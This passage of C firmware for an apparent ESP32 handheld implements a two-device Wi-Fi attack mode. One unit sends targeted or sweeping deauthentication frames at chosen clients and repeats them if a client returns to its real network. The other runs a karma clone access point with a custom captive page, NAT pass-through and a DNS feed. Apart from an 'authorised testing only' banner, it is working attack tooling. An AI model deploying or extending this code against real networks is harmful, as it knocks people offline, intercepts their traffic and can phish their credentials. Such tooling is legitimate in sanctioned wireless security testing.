    poom_arduboy_clear();
    poom_arduboy_set_text_size(1);
    poom_arduboy_set_cursor((int16_t)((ARDUBOY_WIDTH - ((int)strlen(title) * 6)) / 2), 2);
    (void)poom_arduboy_print(title);
    poom_arduboy_fill_rect(0, 0, ARDUBOY_WIDTH, 11, INVERT);
}

static void pp_mac_str_(char *out, size_t n, const uint8_t *m)
{
    (void)snprintf(out, n, "%02X:%02X:%02X:%02X:%02X:%02X",
                   m[0], m[1], m[2], m[3], m[4], m[5]);
}

/* Compact client id for narrow status lines: OUI vendor + last two bytes, or a
 * short tail for a randomized MAC, or the full MAC when the OUI is unknown. */
static void pp_short_id_(char *out, size_t n, const uint8_t *m)
{
    if (menu_wifi_detector_oui_is_random(m))
    {
        (void)snprintf(out, n, "~rnd %02X%02X", m[4], m[5]);
        return;
    }
    const char *vendor = menu_wifi_detector_oui_vendor(m);
    if (vendor != NULL)
    {
        (void)snprintf(out, n, "%.9s %02X%02X", vendor, m[4], m[5]);
    }
    else
    {
        (void)snprintf(out, n, "%02X%02X%02X%02X%02X%02X",
                       m[0], m[1], m[2], m[3], m[4], m[5]);
    }
}

static void pp_draw_confirm_(void)
{
    pp_header_("POOM PARTY");
    poom_arduboy_set_cursor(0, 16);
    (void)poom_arduboy_print(F("AUTHORISED TESTING"));
    poom_arduboy_set_cursor(0, 26);
    (void)poom_arduboy_print(F("ONLY. Networks you"));
    poom_arduboy_set_cursor(0, 36);
    (void)poom_arduboy_print(F("own or may assess."));
    poom_arduboy_set_cursor(0, 56);
    (void)poom_arduboy_print(F("A:CONTINUE"));
    poom_arduboy_set_cursor(84, 56);
    (void)poom_arduboy_print(F("B:EXIT"));
    poom_arduboy_display();
}

static void pp_draw_pairing_(void)
{
    char line[22];
    pp_header_("PAIRING");
    poom_arduboy_draw_rect(0, 12, ARDUBOY_WIDTH, 40, WHITE);
    if (s_paired)
    {
        poom_arduboy_set_cursor(10, 20);
        (void)poom_arduboy_print(F("PARTNER FOUND"));
        pp_mac_str_(line, sizeof(line), s_partner_mac);
        poom_arduboy_set_cursor(6, 34);
        (void)poom_arduboy_print(line);
        poom_arduboy_set_cursor(0, 56);
        (void)poom_arduboy_print(F("A:ROLES"));
    }
    else
    {
        poom_arduboy_set_cursor(6, 24);
        (void)poom_arduboy_print(F("Searching for the"));
        poom_arduboy_set_cursor(6, 34);
        (void)poom_arduboy_print(F("other POOM..."));
    }
    poom_arduboy_set_cursor(84, 56);
    (void)poom_arduboy_print(F("B:EXIT"));
    poom_arduboy_display();
}

static void pp_draw_role_(void)
{
    pp_header_("PICK ROLE");
    poom_arduboy_draw_rect(0, 12, ARDUBOY_WIDTH, 40, WHITE);
    poom_arduboy_set_cursor(20, 20);
    (void)poom_arduboy_print(F("TWIN  (clone)"));
    if (s_role_sel == 0U) poom_arduboy_fill_rect(0, 18, ARDUBOY_WIDTH, 11, INVERT);
    poom_arduboy_set_cursor(20, 34);
    (void)poom_arduboy_print(F("EVIL  (deauth)"));
    if (s_role_sel == 1U) poom_arduboy_fill_rect(0, 32, ARDUBOY_WIDTH, 11, INVERT);
    poom_arduboy_set_cursor(0, 56);
    (void)poom_arduboy_print(F("A:PICK"));
    poom_arduboy_set_cursor(60, 56);
    (void)poom_arduboy_print(F("UP/DN"));
    poom_arduboy_set_cursor(100, 56);
    (void)poom_arduboy_print(F("B:<"));
    poom_arduboy_display();
}

static void pp_draw_twin_(void)
{
    char line[22];
    pp_header_("TWIN");

    char id[20];

    poom_arduboy_set_cursor(0, 13);
    if (s_twin_ssid[0] != '\0') { (void)snprintf(line, sizeof(line), "Cloning %.12s", s_twin_ssid); (void)poom_arduboy_print(line); }
    else                        (void)poom_arduboy_print(F("Waiting for probe"));

    /* channel + security + link. The clone always broadcasts OPEN, so a WPA2
     * target will not auto-roam to it - surfacing OPEN here is the cue for why
     * roaming only works against open targets. */
    (void)snprintf(line, sizeof(line), "CH%u OPEN %s",
                   (unsigned)s_op_channel, s_paired ? "LINK" : "solo");
    poom_arduboy_set_cursor(0, 24);
    (void)poom_arduboy_print(line);

    /* Who is on the clone. "GOT TARGET" is the exact hand-off client matching;
     * with a randomised join MAC it usually shows the generic "connected". */
    if (s_twin_got_target && s_twin_have_client)
    {
        (void)snprintf(line, sizeof(line), "Client: GOT TARGET");
    }
    else if (s_twin_have_client)
    {
        pp_short_id_(id, sizeof(id), s_twin_client);
        (void)snprintf(line, sizeof(line), "Client: %.11s", id);
    }
    else
    {
        (void)snprintf(line, sizeof(line), "Client: none yet");
    }
    poom_arduboy_set_cursor(0, 35);
    (void)poom_arduboy_print(line);

    /* Pass-through / internet status - the at-a-glance confirmation Ryan asked
     * for. Outline box = pass-through up (uplink has IP, NAT on); filled box =
     * a client is actually online through it. */
    const char *net;
    if (!s_passthrough)          net = "NET: clone only";
    else if (s_twin_have_client) net = "NET: ONLINE";
    else                         net = "NET: pass-thru up";
    poom_arduboy_set_cursor(0, 46);
    (void)poom_arduboy_print(net);
    if (s_passthrough && s_twin_have_client) poom_arduboy_fill_rect(119, 46, 7, 7, WHITE);
    else if (s_passthrough)                  poom_arduboy_draw_rect(119, 46, 7, 7, WHITE);

    (void)snprintf(line, sizeof(line), "A:UP <>Pg:%s B:X",
                   s_twin_custom_page ? "ON" : "OFF");
    poom_arduboy_set_cursor(0, 56);
    (void)poom_arduboy_print(line);
    poom_arduboy_display();
}

/* Shown while a blocking scan runs, so the screen never looks frozen. */
static void pp_draw_scanning_(const char *title, bool show_found)
{
    char line[22];
    pp_header_(title);
    poom_arduboy_set_cursor(0, 20);
    (void)poom_arduboy_print(F("Scanning..."));
    /* little moving blip so it is visibly alive */
    if (((pp_now_ms_() / 250U) & 1U) != 0U) poom_arduboy_fill_rect(96, 20, 6, 6, WHITE);
    if (s_scan_ch > 0U)
    {
        (void)snprintf(line, sizeof(line), "ch %u  pass %u/%u",
                       (unsigned)s_scan_ch, (unsigned)s_scan_pass,
                       (unsigned)PP_SCAN_PASSES);
        poom_arduboy_set_cursor(0, 32);
        (void)poom_arduboy_print(line);
    }
    if (show_found)
    {
        (void)snprintf(line, sizeof(line), "found %u", (unsigned)s_all_count);
        poom_arduboy_set_cursor(0, 44);
        (void)poom_arduboy_print(line);
    }
    poom_arduboy_display();
}

static void pp_draw_twin_uplink_(void)
{
    char line[22];
    pp_header_("UPLINK");
    if (s_uplink_connecting)
    {
        poom_arduboy_set_cursor(0, 16);
        (void)poom_arduboy_print(F("Connecting to:"));
        poom_arduboy_set_cursor(0, 26);
        (void)poom_arduboy_print(s_uplink_ssid);
        const char *st = poom_wifi_ctrl_sta_has_ip()
                             ? "Got IP - pass-through"
                             : (poom_wifi_ctrl_sta_is_connected() ? "Linked, waiting IP..."
                                                                  : "Joining...");
        poom_arduboy_set_cursor(0, 40);
        (void)poom_arduboy_print(st);
        /* one radio: the uplink drags the clone onto the uplink's channel, so
         * it no longer matches the target AP's channel. */
        poom_arduboy_set_cursor(0, 48);
        (void)poom_arduboy_print(F("Clone moves to its CH"));
        poom_arduboy_set_cursor(0, 56);
        (void)poom_arduboy_print(F("B:CANCEL"));
    }
    else if (s_uplink_count == 0U)
    {
        poom_arduboy_set_cursor(0, 16);
        (void)poom_arduboy_print(F("No saved Wi-Fi."));
        poom_arduboy_set_cursor(0, 28);
        (void)poom_arduboy_print(F("Add one in Settings"));
        poom_arduboy_set_cursor(0, 38);
        (void)poom_arduboy_print(F("> WIFI PROFILES,"));
        poom_arduboy_set_cursor(0, 48);
        (void)poom_arduboy_print(F("then come back."));
        poom_arduboy_set_cursor(0, 56);
        (void)poom_arduboy_print(F("B:BACK"));
    }
    else
    {
        if (s_uplink_sel < s_uplink_scroll) s_uplink_scroll = s_uplink_sel;
        if (s_uplink_sel >= s_uplink_scroll + 4U) s_uplink_scroll = (uint16_t)(s_uplink_sel - 3U);
        for (uint16_t row = 0U; row < 4U; row++)
        {
            uint16_t idx = (uint16_t)(s_uplink_scroll + row);
            if (idx >= s_uplink_count) break;
            int16_t y = (int16_t)(13 + row * 10);
            (void)snprintf(line, sizeof(line), "%.18s", s_uplinks[idx].ssid);
            poom_arduboy_set_cursor(2, y);
            (void)poom_arduboy_print(line);
            if (idx == s_uplink_sel)
            {
                poom_arduboy_fill_rect(0, (int16_t)(y - 1), ARDUBOY_WIDTH, 9, INVERT);
            }
        }
        poom_arduboy_set_cursor(0, 56);
        (void)poom_arduboy_print(F("A:LINK  UP/DN  B:<"));
    }
    poom_arduboy_display();
}

static void pp_draw_evil_all_(void)
{
    char line[22];
    if (s_scanning) { pp_draw_scanning_("ALL CLIENTS", true); return; }
    (void)snprintf(line, sizeof(line), "CLIENTS %u", (unsigned)s_all_count);
    pp_header_(line);
    if (s_all_count == 0U)
    {
        poom_arduboy_set_cursor(4, 20);
        (void)poom_arduboy_print(F("A: scan all clients"));
        poom_arduboy_set_cursor(4, 32);
        (void)poom_arduboy_print(F("L: pick a network"));
        poom_arduboy_set_cursor(4, 44);
        (void)poom_arduboy_print(F("B: back"));
    }
    else
    {
        if (s_all_sel < s_all_scroll) s_all_scroll = s_all_sel;
        if (s_all_sel >= s_all_scroll + 4U) s_all_scroll = (uint16_t)(s_all_sel - 3U);
        for (uint16_t row = 0U; row < 4U; row++)
        {
            uint16_t idx = (uint16_t)(s_all_scroll + row);
            if (idx >= s_all_count) break;
            int16_t y = (int16_t)(13 + row * 10);
            const uint8_t *m = s_all_clients[idx];
            if (s_show_mac)
            {
                (void)snprintf(line, sizeof(line),
                               "%02X%02X%02X%02X%02X%02X c%u",
                               m[0], m[1], m[2], m[3], m[4], m[5],
                               (unsigned)s_all_ch[idx]);
            }
            else if (menu_wifi_detector_oui_is_random(m))
            {
                /* locally-administered (randomized/private) MAC - no vendor */
                (void)snprintf(line, sizeof(line), "~random %02X%02X c%u",
                               m[4], m[5], (unsigned)s_all_ch[idx]);
            }
            else
            {
                const char *vendor = menu_wifi_detector_oui_vendor(m);
                if (vendor != NULL)
                {
                    (void)snprintf(line, sizeof(line), "%.11s %02X%02X",
                                   vendor, m[4], m[5]);
                }
                else
                {
                    /* real OUI but not in the table: show OUI + tail */
                    (void)snprintf(line, sizeof(line), "%02X%02X%02X %02X%02X",
                                   m[0], m[1], m[2], m[4], m[5]);
                }
            }
            poom_arduboy_set_cursor(2, y);
            (void)poom_arduboy_print(line);
            if (idx == s_all_sel)
            {
                poom_arduboy_fill_rect(0, (int16_t)(y - 1), ARDUBOY_WIDTH, 9, INVERT);
            }
        }
    }
    poom_arduboy_set_cursor(0, 56);
    (void)poom_arduboy_print((s_all_count > 0U) ? F("A:PICK") : F("A:SCAN"));
    poom_arduboy_set_cursor(44, 56);
    (void)poom_arduboy_print(s_show_mac ? F("L:OUI") : F("L:MAC"));
    poom_arduboy_set_cursor(82, 56);
    (void)poom_arduboy_print(F("R:RE B:<"));
    poom_arduboy_display();
}

static void pp_draw_evil_scan_(void)
{
    char line[22];
    if (s_scanning) { pp_draw_scanning_("APS", false); return; }
    (void)snprintf(line, sizeof(line), "APS %u", (unsigned)s_ap_count);
    pp_header_(line);
    if (s_ap_count == 0U)
    {
        poom_arduboy_set_cursor(10, 28);
        (void)poom_arduboy_print(F("A:SCAN"));
    }
    else
    {
        if (s_ap_sel < s_ap_scroll) s_ap_scroll = s_ap_sel;
        if (s_ap_sel >= s_ap_scroll + 4U) s_ap_scroll = s_ap_sel - 3U;
        for (uint16_t row = 0U; row < 4U; row++)
        {
            uint16_t idx = s_ap_scroll + row;
            if (idx >= s_ap_count) break;
            int16_t y = (int16_t)(13 + row * 10);
            (void)snprintf(line, sizeof(line), "%.13s c%u", (const char *)s_aps[idx].ssid, (unsigned)s_aps[idx].primary);
            poom_arduboy_set_cursor(2, y);
            (void)poom_arduboy_print(line);
            if (idx == s_ap_sel) poom_arduboy_fill_rect(0, (int16_t)(y - 1), ARDUBOY_WIDTH, 9, INVERT);
        }
    }
    poom_arduboy_set_cursor(0, 56);
    (void)poom_arduboy_print((s_ap_count > 0U) ? F("A:PICK") : F("A:SCAN"));
    poom_arduboy_set_cursor(84, 56);
    (void)poom_arduboy_print(F("B:EXIT"));
    poom_arduboy_display();
}

static void pp_draw_evil_clients_(void)
{
    char line[22];
    if (s_scanning) { pp_draw_scanning_("CLIENTS", false); return; }
    (void)snprintf(line, sizeof(line), "CLIENTS %u", (unsigned)s_client_count);
    pp_header_(line);
    if (s_client_count == 0U)
    {
        poom_arduboy_set_cursor(6, 28);
        (void)poom_arduboy_print(F("None seen. A:RESCAN"));
    }
    else
    {
        for (uint16_t row = 0U; row < 4U; row++)
        {
            if (row >= s_client_count) break;
            int16_t y = (int16_t)(13 + row * 10);
            pp_mac_str_(line, sizeof(line), s_clients[row]);
            poom_arduboy_set_cursor(2, y);
            (void)poom_arduboy_print(line);
            if (row == s_client_sel) poom_arduboy_fill_rect(0, (int16_t)(y - 1), ARDUBOY_WIDTH, 9, INVERT);
        }
    }
    poom_arduboy_set_cursor(0, 56);
    (void)poom_arduboy_print(F("A:NEXT"));
    poom_arduboy_set_cursor(84, 56);
    (void)poom_arduboy_print(F("B:<"));
    poom_arduboy_display();
}

static void pp_draw_evil_mode_(void)
{
    pp_header_("MODE");
    poom_arduboy_draw_rect(0, 12, ARDUBOY_WIDTH, 40, WHITE);
    poom_arduboy_set_cursor(10, 20);
    (void)poom_arduboy_print(F("TARGETED (one)"));
    if (!s_sweep_mode) poom_arduboy_fill_rect(0, 18, ARDUBOY_WIDTH, 11, INVERT);
    poom_arduboy_set_cursor(10, 34);
    (void)poom_arduboy_print(s_sweep_cycle ? F("SWEEP (cycle)") : F("SWEEP (1 pass)"));
    if (s_sweep_mode) poom_arduboy_fill_rect(0, 32, ARDUBOY_WIDTH, 11, INVERT);
    poom_arduboy_set_cursor(0, 56);
    (void)poom_arduboy_print(F("A:GO UP/DN B:<"));
    poom_arduboy_display();
}

static void pp_draw_evil_run_(void)
{
    char line[32];
    pp_header_(s_guard ? "GUARD" : "EVIL");

    if (s_guard)
    {
        char id[20];
        poom_arduboy_set_cursor(0, 13);
        (void)poom_arduboy_print(s_evil_target_caught ? F("Caught: deauth off")
                                                      : F("Guard: holding"));
        /* which client we are holding (the hand-off target, Evil side) */
        pp_short_id_(id, sizeof(id), s_clients[s_client_sel]);
        (void)snprintf(line, sizeof(line), "Held %.15s", id);
        poom_arduboy_set_cursor(0, 23);
        (void)poom_arduboy_print(line);
        /* counters lifted up off the bottom bar */
        (void)snprintf(line, sizeof(line), "DNS:%lu caught:%u",
                       (unsigned long)s_dns_total, (unsigned)s_caught_count);
        poom_arduboy_set_cursor(0, 33);
        (void)poom_arduboy_print(line);
        /* newest DNS line, if any (feed fills once a DNS tap is wired) */
        if (s_dns_feed_count > 0U)
        {
            uint16_t slot = (uint16_t)((s_dns_feed_count - 1U) % PP_DNS_FEED_MAX);
            poom_arduboy_set_cursor(0, 44);
            (void)poom_arduboy_print(s_dns_feed[slot]);
        }
    }
    else
    {
        (void)snprintf(line, sizeof(line), "%.13s c%u",
                       (const char *)s_target_ap.ssid, (unsigned)s_op_channel);
        poom_arduboy_set_cursor(0, 14);
        (void)poom_arduboy_print(line);
        pp_mac_str_(line, sizeof(line), s_clients[s_client_sel]);
        poom_arduboy_set_cursor(0, 24);
        (void)poom_arduboy_print(line);
        (void)snprintf(line, sizeof(line), "frames:%lu", (unsigned long)s_deauth_pulses);
        poom_arduboy_set_cursor(0, 34);
        (void)poom_arduboy_print(line);
        /* pulse blip */
        if ((s_deauth_pulses & 1U) != 0U) poom_arduboy_fill_rect(110, 34, 6, 6, WHITE);
        /* target security: an OPEN target can roam to the (open) twin; a
         * secured one will not auto-join it, so flag that here. */
        (void)snprintf(line, sizeof(line), "%s  tgt:%s",
                       s_sweep_mode ? "SWEEP" : "TARGET",
                       (s_target_ap.authmode == WIFI_AUTH_OPEN) ? "OPEN" : "WPA2");
        poom_arduboy_set_cursor(0, 44);
        (void)poom_arduboy_print(line);
    }
    poom_arduboy_set_cursor(84, 56);
    (void)poom_arduboy_print(F("B:STOP"));
    poom_arduboy_display();
}

static void pp_draw_(void)
{
    switch (s_screen)
    {
        case PP_SCREEN_CONFIRM:       pp_draw_confirm_();       break;
        case PP_SCREEN_PAIRING:       pp_draw_pairing_();       break;
        case PP_SCREEN_ROLE:          pp_draw_role_();          break;
        case PP_SCREEN_TWIN_STATUS:   pp_draw_twin_();          break;
        case PP_SCREEN_TWIN_UPLINK:   pp_draw_twin_uplink_();   break;
        case PP_SCREEN_EVIL_ALL:      pp_draw_evil_all_();      break;
        case PP_SCREEN_EVIL_SCAN:     pp_draw_evil_scan_();     break;
        case PP_SCREEN_EVIL_CLIENTS:  pp_draw_evil_clients_();  break;
        case PP_SCREEN_EVIL_MODE:     pp_draw_evil_mode_();     break;
        case PP_SCREEN_EVIL_RUN:
        case PP_SCREEN_EVIL_GUARD:    pp_draw_evil_run_();      break;
        default:                      pp_draw_confirm_();       break;
    }
}

/* ========================================================================== */
/*  Task loop                                                                 */
/* ========================================================================== */
static void pp_task_(void *arg)
{
    (void)arg;
    uint32_t last_hb = 0U;

    while (s_active)
    {
        if (s_exit_requested) { pp_exit_(); break; }

        uint32_t now = pp_now_ms_();

        /* heartbeat/pairing beacon. Keep broadcasting HELLO until we have left
         * the pairing screens, not merely until *we* have paired: the POOM that
         * pairs first must keep advertising so its partner can pair too. */
        if (s_link_up && (now - last_hb > 1000U))
        {
            last_hb = now;
            bool still_pairing = (!s_paired) ||
                                 (s_screen == PP_SCREEN_CONFIRM) ||
                                 (s_screen == PP_SCREEN_PAIRING);
            pp_send_(still_pairing ? PP_MSG_HELLO : PP_MSG_HEARTBEAT,
                     s_op_channel, NULL, NULL);

            /* ESP-NOW is fire-and-forget: the single TARGETING packet sent when
             * the attack starts can be lost, leaving Twin showing "none yet".
             * While we are attacking or guarding a target, keep re-announcing it
             * once a second so Twin reliably learns which client to catch. */
            if (!still_pairing && s_role == PP_ROLE_EVIL &&
                (s_evil_running || s_guard) && s_target_ap_valid &&
                (s_client_count > 0U))
            {
                uint16_t ti = (s_sweep_mode && s_evil_running) ? s_sweep_idx
                                                               : s_client_sel;
                if (ti < s_client_count)
                {
                    pp_send_(PP_MSG_TARGETING, s_op_channel, s_clients[ti], NULL);
                }
            }

            /* Twin: once the designated target has joined, tell Evil whether it
             * is still on the clone. CAUGHT -> Evil holds deauth (so the caught
             * client's uplink isn't jammed); LEFT -> Evil resumes to pull it
             * back. Re-sent every heartbeat so a single lost packet can't strand
             * Evil in the wrong state. */
            if (!still_pairing && s_role == PP_ROLE_TWIN && s_twin_target_acquired)
            {
                pp_send_(s_twin_have_client ? PP_MSG_TARGET_CAUGHT
                                            : PP_MSG_TARGET_LEFT,
                         s_op_channel, NULL, NULL);
            }

            /* Twin: re-assert the custom portal once a second. Karma calls
             * apply_saved_portal() every time it (re)clones an SSID, which would
             * otherwise revert the page, so keep setting it while Custom is on. */
            if (s_role == PP_ROLE_TWIN && s_twin_custom_page)
            {
                poom_wifi_captive_set_portal_file(PP_PORTAL_PATH);
            }
        }

        if (s_role == PP_ROLE_TWIN && s_screen == PP_SCREEN_TWIN_STATUS)
        {
            if (s_twin_ssid[0] == '\0')
            {
                (void)poom_wifi_karma_get_active_ssid(s_twin_ssid, sizeof(s_twin_ssid));
            }
            pp_twin_poll_clients_();
            if (!s_passthrough && s_twin_have_client && poom_wifi_ctrl_sta_has_ip())
            {
                pp_twin_try_passthrough_();
            }
        }
        else if (s_role == PP_ROLE_TWIN && s_screen == PP_SCREEN_TWIN_UPLINK && s_uplink_connecting)
        {
            /* Uplink joining: once the STA has an IP, enable NAPT so the clone
             * passes clients through, then drop back to the Twin screen. If no
             * IP arrives in time, fall back to clone-only and say so. */
            if (poom_wifi_ctrl_sta_has_ip())
            {
                pp_twin_try_passthrough_();
                s_uplink_connecting = false;
                s_screen = PP_SCREEN_TWIN_STATUS;
                (void)snprintf(s_banner, sizeof(s_banner),
                               s_passthrough ? "Pass-through on" : "No NAT - clone only");
            }
            else if (now - s_uplink_mark_ms > PP_UPLINK_TIMEOUT_MS)
            {
                s_uplink_connecting = false;
                s_screen = PP_SCREEN_TWIN_STATUS;
                (void)snprintf(s_banner, sizeof(s_banner), "No uplink - clone only");
            }
        }
        else if (s_role == PP_ROLE_EVIL && s_screen == PP_SCREEN_EVIL_RUN)
        {
            s_deauth_pulses = poom_wifi_attacks_deauth_client_is_running()
                                  ? (s_deauth_pulses + 1U) : s_deauth_pulses;

            /* Twin confirmed the target is on the clone -> stop deauth, guard.
             * Driven by the re-sent CAUGHT signal (not the permanent caught
             * set) so a later LEFT can resume the same client. */
            if (s_evil_running && !s_sweep_mode && s_evil_target_caught)
            {
                pp_evil_stop_();
                s_guard = true;
                s_screen = PP_SCREEN_EVIL_GUARD;
                s_guard_mark_ms = now;
            }
            else if (s_evil_running && s_sweep_mode)
            {
                /* auto sweep: advance when caught or dwell elapses */
                bool advance = false;
                if (pp_is_caught_(s_clients[s_sweep_idx])) advance = true;
                else if (now - s_sweep_mark_ms > PP_SWEEP_DWELL_MS) advance = true;

                if (advance)
                {
                    pp_evil_stop_();
                    /* find next not-caught client */
                    uint16_t tried = 0U;
                    do {
                        s_sweep_idx = (uint16_t)((s_sweep_idx + 1U) % (s_client_count ? s_client_count : 1U));
                        tried++;
                    } while (pp_is_caught_(s_clients[s_sweep_idx]) && tried <= s_client_count);

                    bool all_caught = (s_caught_count >= s_client_count);
                    if (all_caught || (s_sweep_idx == 0U && s_sweep_cycle == 0U))
                    {
                        /* one pass done (or everyone caught) -> guard */
                        s_guard = true;
                        s_screen = PP_SCREEN_EVIL_GUARD;
                        s_guard_mark_ms = now;
                    }
                    else
                    {
                        s_client_sel = s_sweep_idx;
                        pp_send_(PP_MSG_TARGETING, s_op_channel, s_clients[s_sweep_idx], NULL);
                        poom_wifi_attacks_deauth_client_start(&s_target_ap, s_clients[s_sweep_idx]);
                        s_evil_running = true;
                        s_sweep_mark_ms = now;
                    }
                }
            }
        }
        else if (s_role == PP_ROLE_EVIL && s_screen == PP_SCREEN_EVIL_GUARD)
        {
            if (s_evil_resume_req && !s_sweep_mode)
            {
                /* Twin says the target left the clone (e.g. reconnected to its
                 * real Wi-Fi): resume deauth on the same client to pull it back.
                 * s_evil_target_caught is already clear, so EVIL_RUN won't
                 * immediately bounce us back here. */
                s_evil_resume_req = false;
                if (s_target_ap_valid && (s_client_count > 0U) &&
                    (s_client_sel < s_client_count))
                {
                    poom_wifi_attacks_deauth_client_start(&s_target_ap,
                                                          s_clients[s_client_sel]);
                    s_evil_running = true;
                    s_guard = false;
                    s_screen = PP_SCREEN_EVIL_RUN;
                    s_deauth_pulses = 0U;
                }
            }
            /* Guard: if Twin reported a drift, nudge the client once, rate
             * limited so a flapping client can't turn this back into a flood. */
            else if (s_renudge_req && (now - s_guard_mark_ms > PP_GUARD_RENUDGE_MS))
            {
                if (s_target_ap_valid && s_client_count > 0U)
                {
                    poom_wifi_attacks_deauth_client_once(&s_target_ap, s_clients[s_client_sel]);
                    s_guard_mark_ms = now;
                }
                s_renudge_req = false;
            }
        }

        pp_draw_();
        vTaskDelay(pdMS_TO_TICKS(PP_REFRESH_MS));
    }

    s_task = NULL;
    vTaskDelete(NULL);
}

/* ========================================================================== */
/*  Buttons                                                                   */
/* ========================================================================== */
static void pp_enter_pairing_(void)
{
    /* Bring Wi-Fi up (APSTA) on the control channel, then start ESP-NOW. */
    s_op_channel = PP_CONTROL_CHANNEL;
    (void)pp_wifi_bringup_(s_op_channel);
    (void)pp_link_start_(s_op_channel);
    s_screen = PP_SCREEN_PAIRING;
}

static void pp_button_cb_(const poom_sbus_msg_t *msg, void *user)
{
    (void)user;
    struct { uint8_t button; uint8_t event; uint32_t ts_ms; } b;
    if ((msg == NULL) || (msg->len < sizeof(b))) return;
    memcpy(&b, msg->data, sizeof(b));
    if (b.event != BUTTON_SINGLE_CLICK) return;

    switch (s_screen)
    {
        case PP_SCREEN_CONFIRM:
            if (b.button == BTN_A) pp_enter_pairing_();
            else if (b.button == BTN_B) s_exit_requested = true;
            break;

        case PP_SCREEN_PAIRING:
            if (b.button == BTN_A && s_paired) s_screen = PP_SCREEN_ROLE;
            else if (b.button == BTN_B) s_exit_requested = true;
            break;

        case PP_SCREEN_ROLE:
            if (b.button == BTN_UP || b.button == BTN_DOWN)
                s_role_sel ^= 1U;
            else if (b.button == BTN_A)
            {
                if (s_role_sel == 0U)
                {
                    s_role = PP_ROLE_TWIN;
                    s_twin_ssid[0] = '\0';
                    if (pp_twin_start_() == ESP_OK) s_screen = PP_SCREEN_TWIN_STATUS;
                    else (void)snprintf(s_banner, sizeof(s_banner), "Twin start fail");
                }
                else
                {
                    s_role = PP_ROLE_EVIL;
                    s_show_mac = false;
                    /* Land on the client screen with an empty list and let the
                     * user start the scan with A - don't silently kick off a
                     * mystery scan the moment EVIL is chosen. Clear the list
                     * here (once) so later rescans accumulate. */
                    s_all_count = 0U;
                    s_all_sel = 0U;
                    s_all_scroll = 0U;
                    s_screen = PP_SCREEN_EVIL_ALL;
                }
            }
            else if (b.button == BTN_B) s_screen = PP_SCREEN_PAIRING;
            break;

        case PP_SCREEN_TWIN_STATUS:
            if (b.button == BTN_A)
            {
                /* open the uplink picker (saved Wi-Fi) for pass-through */
                pp_uplink_load_();
                s_screen = PP_SCREEN_TWIN_UPLINK;
            }
            else if (b.button == BTN_LEFT || b.button == BTN_RIGHT)
            {
                /* toggle the custom captive page on/off */
                s_twin_custom_page = !s_twin_custom_page;
                if (s_twin_custom_page) poom_wifi_captive_set_portal_file(PP_PORTAL_PATH);
                else                    poom_wifi_captive_apply_saved_portal();
            }
            else if (b.button == BTN_B)
            {
                pp_twin_stop_();
                s_role = PP_ROLE_NONE;
                s_screen = PP_SCREEN_ROLE;
            }
            break;

        case PP_SCREEN_TWIN_UPLINK:
            if (s_uplink_connecting)
            {
                /* while connecting, B cancels back to the Twin status screen */
                if (b.button == BTN_B) { s_uplink_connecting = false; s_screen = PP_SCREEN_TWIN_STATUS; }
            }
            else if (b.button == BTN_UP && s_uplink_sel > 0U) s_uplink_sel--;
            else if (b.button == BTN_DOWN && (s_uplink_sel + 1U) < s_uplink_count) s_uplink_sel++;
            else if (b.button == BTN_A && s_uplink_count > 0U)
            {
                (void)snprintf(s_uplink_ssid, sizeof(s_uplink_ssid), "%.32s", s_uplinks[s_uplink_sel].ssid);
                const char *pw = s_uplinks[s_uplink_sel].pass;
                (void)poom_wifi_ctrl_sta_connect(s_uplink_ssid, (pw[0] != '\0') ? pw : NULL);
                s_uplink_connecting = true;
                s_uplink_mark_ms = pp_now_ms_();
            }
            else if (b.button == BTN_B) s_screen = PP_SCREEN_TWIN_STATUS;
            break;

        case PP_SCREEN_EVIL_ALL:
            if (b.button == BTN_UP && s_all_sel > 0U) s_all_sel--;
            else if (b.button == BTN_DOWN && (s_all_sel + 1U) < s_all_count) s_all_sel++;
            else if (b.button == BTN_LEFT)
            {
                /* empty list: LEFT = pick one network instead (per-AP mode).
                 * populated list: LEFT = toggle OUI vendor vs full MAC. */
                if (s_all_count == 0U) s_screen = PP_SCREEN_EVIL_SCAN;
                else s_show_mac = !s_show_mac;
            }
            else if (b.button == BTN_RIGHT) pp_evil_scan_all_clients_();
            else if (b.button == BTN_A)
            {
                if (s_all_count == 0U) { pp_evil_scan_all_clients_(); }
                else
                {
                    /* build a deauth target from the chosen client's AP; the
                     * sweep set is just this one client in the broad path. */
                    memset(&s_target_ap, 0, sizeof(s_target_ap));
                    memcpy(s_target_ap.bssid, s_all_bssid[s_all_sel], 6);
                    s_target_ap.primary = s_all_ch[s_all_sel];
                    s_target_ap_valid = true;
                    s_client_count = 1U;
                    memcpy(s_clients[0], s_all_clients[s_all_sel], 6);
                    s_client_sel = 0U;
                    s_evil_broad = true;
                    s_screen = PP_SCREEN_EVIL_MODE;
                }
            }
            /* B = back to role select (consistent exit), not another scan. */
            else if (b.button == BTN_B)
            {
                s_role = PP_ROLE_NONE;
                s_screen = PP_SCREEN_ROLE;
            }
            break;

        case PP_SCREEN_EVIL_SCAN:
            if (b.button == BTN_UP && s_ap_sel > 0U) s_ap_sel--;
            else if (b.button == BTN_DOWN && (s_ap_sel + 1U) < s_ap_count) s_ap_sel++;
            else if (b.button == BTN_A)
            {
                if (s_ap_count == 0U) { pp_evil_scan_aps_(); }
                else
                {
                    s_target_ap = s_aps[s_ap_sel];
                    s_target_ap_valid = true;
                    /* show the scanning banner on the clients screen during the
                     * blocking sniff rather than looking frozen on the AP list. */
                    s_screen = PP_SCREEN_EVIL_CLIENTS;
                    pp_evil_sniff_clients_();
                }
            }
            /* B = back to the all-clients screen we came from. */
            else if (b.button == BTN_B) s_screen = PP_SCREEN_EVIL_ALL;
            break;

        case PP_SCREEN_EVIL_CLIENTS:
            if (b.button == BTN_UP && s_client_sel > 0U) s_client_sel--;
            else if (b.button == BTN_DOWN && (s_client_sel + 1U) < s_client_count) s_client_sel++;
            else if (b.button == BTN_A)
            {
                if (s_client_count == 0U) pp_evil_sniff_clients_();
                else { s_evil_broad = false; s_screen = PP_SCREEN_EVIL_MODE; }
            }
            else if (b.button == BTN_B) s_screen = PP_SCREEN_EVIL_SCAN;
            break;

        case PP_SCREEN_EVIL_MODE:
            if (b.button == BTN_UP || b.button == BTN_DOWN)
            {
                if (!s_sweep_mode && b.button == BTN_DOWN) s_sweep_mode = true;
                else if (s_sweep_mode && b.button == BTN_UP) s_sweep_mode = false;
                else if (s_sweep_mode) s_sweep_cycle ^= 1U; /* toggle cycle/1-pass */
            }
            else if (b.button == BTN_A)
            {
                s_caught_count = 0U;
